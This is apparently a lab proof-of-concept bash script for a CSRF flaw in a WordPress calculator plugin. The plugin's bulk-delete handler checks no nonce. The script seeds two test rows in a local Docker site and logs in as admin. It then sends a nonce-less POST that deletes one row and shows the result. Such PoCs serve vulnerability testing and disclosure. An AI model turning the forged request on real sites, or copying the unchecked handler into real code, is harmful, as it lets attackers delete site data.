#!/usr/bin/env bash
# CSRF: CalcHub_List_Table::process_bulk_action() deletes rows from $_POST['ID']
# without verifying a nonce.  A cross-site POST therefore deletes calculators.
#
# Requires the lab Docker containers (lab/docker-compose.yml) and an admin login.
set -u
WPCLI=docker-test-wpcli-1
SITE=http://localhost:8090
ADMIN_USER=admin
ADMIN_PASS='AdminPass123!'

echo "== seed two rows =="
docker exec "$WPCLI" wp db query \
  "INSERT INTO wp_calculator_builder (title,form,formula,tag) VALUES ('CSRF-A','','','a'),('CSRF-B','','','b');" \
  --path=/var/www/html --allow-root >/dev/null 2>&1
docker exec "$WPCLI" wp db query "SELECT id,title FROM wp_calculator_builder;" \
  --path=/var/www/html --allow-root 2>/dev/null

AID=$(docker exec "$WPCLI" wp db query \
        "SELECT id FROM wp_calculator_builder WHERE title='CSRF-A';" \
        --path=/var/www/html --allow-root --skip-column-names 2>/dev/null | grep -oE '[0-9]+' | head -1)

echo "== log in as administrator =="
CJ=$(mktemp)
curl -s -c "$CJ" "$SITE/wp-login.php" >/dev/null
curl -s -b "$CJ" -c "$CJ" \
  --data-urlencode "log=$ADMIN_USER" --data-urlencode "pwd=$ADMIN_PASS" \
  --data "wp-submit=Log+In&testcookie=1&redirect_to=$SITE/wp-admin/" \
  "$SITE/wp-login.php" -o /dev/null -w "login http=%{http_code}\n"

echo "== cross-site-style POST with NO nonce (delete CSRF-A id=$AID) =="
curl -s -b "$CJ" -X POST "$SITE/wp-admin/admin.php?page=calchub" \
  --data "action=delete-items" --data "ID[]=$AID" -o /dev/null -w "http=%{http_code}\n"

echo "== AFTER (CSRF-A should be gone, CSRF-B should remain) =="
docker exec "$WPCLI" wp db query "SELECT id,title FROM wp_calculator_builder;" \
  --path=/var/www/html --allow-root 2>/dev/null
rm -f "$CJ"
